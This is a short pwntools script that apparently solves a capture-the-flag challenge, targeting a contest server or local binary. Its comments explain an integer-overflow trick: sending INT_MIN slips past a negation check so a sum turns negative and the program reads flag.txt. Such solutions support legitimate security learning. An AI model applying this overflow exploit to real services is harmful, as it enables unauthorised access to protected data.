#!/usr/bin/env python3
from pwn import *
import sys

context.log_level = 'info'

if len(sys.argv) > 1 and sys.argv[1] == 'remote':
    io = remote('oq7qaruz5vsw.boroctf.com', 25287)
else:
    io = process('/work/handout/chal')

# Logic: my=2; read your_number (atoi). if >10000 ->1; if <0 -> negate.
# total = 2 + your_number; if total < 0 -> reads flag.txt.
# INT_MIN = -2147483648: not >10000, is <0 -> neg(INT_MIN)=INT_MIN (still neg).
# total = 2 + (-2147483648) overflows negative -> win.
io.sendlineafter(b'contribute?', b'-2147483648')
io.recvall(timeout=5)
data = io.clean(timeout=2)
print(io.buffer)
